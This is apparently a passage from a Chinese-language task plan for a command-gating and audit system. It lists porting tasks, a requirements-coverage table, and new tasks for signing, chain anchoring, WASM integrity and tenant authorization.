1. **1A.1–1A.10 Web 逻辑迁 WASM / 前端纯壳化**：直接复用 **roselet** 加载封装 + **assay** canonical/seal + P0 `core`/`evidence`/`receipt`，一次性清偿前端技术债、锁定三端逐字节一致——**本次最高优先、最先落地**（后续 P1/P2/P4 前端任务均以此为基座）。
2. **13.1 移植 avakill YAML policy → `rules-data/commands.toml`**：规则库整体搬运，改格式即可用。
3. **7.1 + 7.2 移植 avakill `setup` + laya-guard `install`**：一键装（写配置+备份+diff+撤销）直接复用成熟实现。
4. **13.2 移植 cc-safety-net 命令语义解析**：替换现有 `normalize` 硬编码，识破 sudo/env/bash -c。
5. **13.3 移植 laya-guard 命令链拆分/敏感路径/离线 fallback**：补齐最坏胜出骨架。
6. **12.1 移植 google/anneal receipt 三栏 → `ProofReceipt`**：三栏结构直接映射，P3 receipt 一步到位。
7. **10.1–10.3 移植 assay FiresSpec/Parity/ruleparity**：扩规则入 Lean+对账的范式现成。
8. **4.2 移植 yucun 哈希链结构验证 → `store` 链校验**：审计链校验逻辑直接搬。
9. **19.1 移植 moonpub gates/evidence/gitleaks/pre-commit**：门禁+证据体系整套接入。
10. **5.2 移植 avakill policy 解析 → `policy.toml` 强校验**：校验骨架最小适配。

## 附 B：需求覆盖对照

| 需求章节 | 对应任务组 |
|---|---|
| §0 基线 / 零退步 / P0 修正 | 1、1A、20.1 |
| §5.1 性能（P99） | 18.3 |
| §5.2 可靠性（fail-closed/三端一致） | 2.2、9.5、18.2、20.2 |
| §5.3 安全性（鉴权/租户/签名/防绕过/SRI-CSP） | 3.x、15.x、16.2、16.3 |
| §5.4 合规（持久留痕/可追溯/合规包） | 4.x、19.2 |
| §5.5 可维护性（日志/指标/追踪） | 6.x |
| §5.6 兼容性（版本化/迁移） | 2.6、4.5、5.1 |
| §5.7 形式化保证 / §6.2 双层证明 / P3 | 10.x、11.x、12.x、20.x |
| §5.8 前端 WASM / §6.9 Web 三屏 / 前端纯壳（§2.11） | 1.6、**1A.x**、5.6、7.4、16.1、16.2 |
| §5.9 证据与门禁 / §6.4 留痕 | 4.x、19.x |
| §5.10 供应链与发布 | 19.5、19.6、19.7 |
| §5.11 持久化存储双后端（PG 主用 / SQLite 回退） | 21.x(A0)、23.x(A1)、24.x |
| §6.14 WorkflowGuard 工作流级闸门 | 22.x(B0) |
| §6.1 策略定义/版本/发布 | 5.x |
| §6.3 操作前判定（闸门核心） | 1.1–1.2、2.x、3.x、6.x |
| §6.5 鉴权与多租户 | 3.x |
| §6.6 配置中心与可观测 | 6.x |
| §6.7 真实集成与一键安装 | 7.x、8.x |
| §6.8 HTTP/OpenAPI + SDK | 9.x |
| §6.10 规则库/追踪/防绕过/签名 | 13.x、14.x、15.x、16.3 |
| §6.11 部署与可靠性 | 17.x、18.x |
| §6.12 本地优先与人工确认 | 1.x、7.x |
| §6.13 脱敏与合规包 | 15.x、19.7 |
| §7 分阶段路线图 Done | 20.1 |
| §8 数据约束 | 2.1、3.1、4.1、5.1 |
| 复用来源（assay/yucun/roselet/chime/moonpub/cc-safety-net/avakill/laya-guard/invariant/anneal） | 全文每任务「来源」标注 |

## 附录 C：架构决策新增任务

- [ ] **P4-签名.1** 服务层 Ed25519 签名证据包（`ed25519` crate；复用 `core::receipt` 内容 + anneal receipt 精神）
- [ ] **P4-锚定.1** 核心链锚定：`AuditEntry`/`receipt` 加 `chain_len`+`head_seal`；`verify(anchor)` 包含校验（复用现有 `evidence::chain`）
- [ ] **P4-完整性.1** 构建脚本注入 wasm sha256 → `web/integrity.json` + 前端加载前 fail-closed 比对（复用 roselet wasm 加载封装）
- [ ] **P2-服务端.1** 服务端权威判定 API（axum，服务层），客户端不承载权威（对应 design 附录 Z-4）

## 附录 D：来源补充任务（simple-zanzibar / qintopia-agent-os）

- [ ] **P1-3.x（鉴权）**：引入 `simple-zanzibar = "0.2.1"`（服务层），封装 `ZanzibarEngine`——租户/角色/资源 check/lookup/expand；schema DSL 定义 factseal 的 tenant/role/resource/relation。
- [ ] **P2/P4（治理）**：参考 `qintopia-agent-os` 的 registry(yaml)、agent allowed/forbidden、workflow、deploy smoke/rollback 结构（借结构，不搬 TS）。
- [ ] （可选）接 `release-please` 自动 changelog（借鉴 qintopia）。
